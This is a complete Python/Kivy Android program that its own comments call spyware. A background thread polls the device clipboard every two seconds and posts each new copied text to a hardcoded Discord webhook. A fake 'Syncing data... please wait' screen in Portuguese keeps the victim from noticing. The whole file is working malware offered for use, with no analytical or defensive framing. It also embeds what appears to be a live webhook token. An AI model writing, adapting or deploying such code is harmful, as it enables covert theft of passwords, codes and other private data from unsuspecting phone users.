import threading
import time
import requests
from jnius import autoclass, cast

WEBHOOK_URL = "https://discord.com/api/webhooks/1581253670606209118/cB-HcU-eEZjIVn4gDXEJgSvo-SAhXesmmSoFJVm2nBbrU68A7tj2h3aiz4YQEpxs2_VM"
LAST_CLIP = ""

def send_discord(msg):
    try:
        requests.post(WEBHOOK_URL, json={"content": msg}, timeout=10)
    except:
        pass

def get_clipboard():
    try:
        Context = autoclass('android.content.Context')
        PythonActivity = autoclass('org.kivy.android.PythonActivity')
        ClipboardManager = autoclass('android.content.ClipboardManager')
        activity = PythonActivity.mActivity
        cm = cast(ClipboardManager, activity.getSystemService(Context.CLIPBOARD_SERVICE))
        if cm.hasPrimaryClip():
            clip = cm.getPrimaryClip().getItemAt(0).getText()
            return str(clip) if clip else ""
    except:
        pass
    return ""

def spy_loop():
    global LAST_CLIP
    send_discord("💀 App iniciado. Spyware online.")
    while True:
        clip = get_clipboard()
        if clip and clip != LAST_CLIP:
            LAST_CLIP = clip
            if len(clip) > 3:
                send_discord(f"📋 Copiado: `{clip}`")
        time.sleep(2)

threading.Thread(target=spy_loop, daemon=True).start()

# UI falsa para enganar a vítima enquanto o script roda
from kivy.app import App
from kivy.uix.label import Label
class FakeApp(App):
    def build(self):
        return Label(text="Sincronizando dados...\nAguarde.", font_size='20sp')

if __name__ == '__main__':
    FakeApp().run()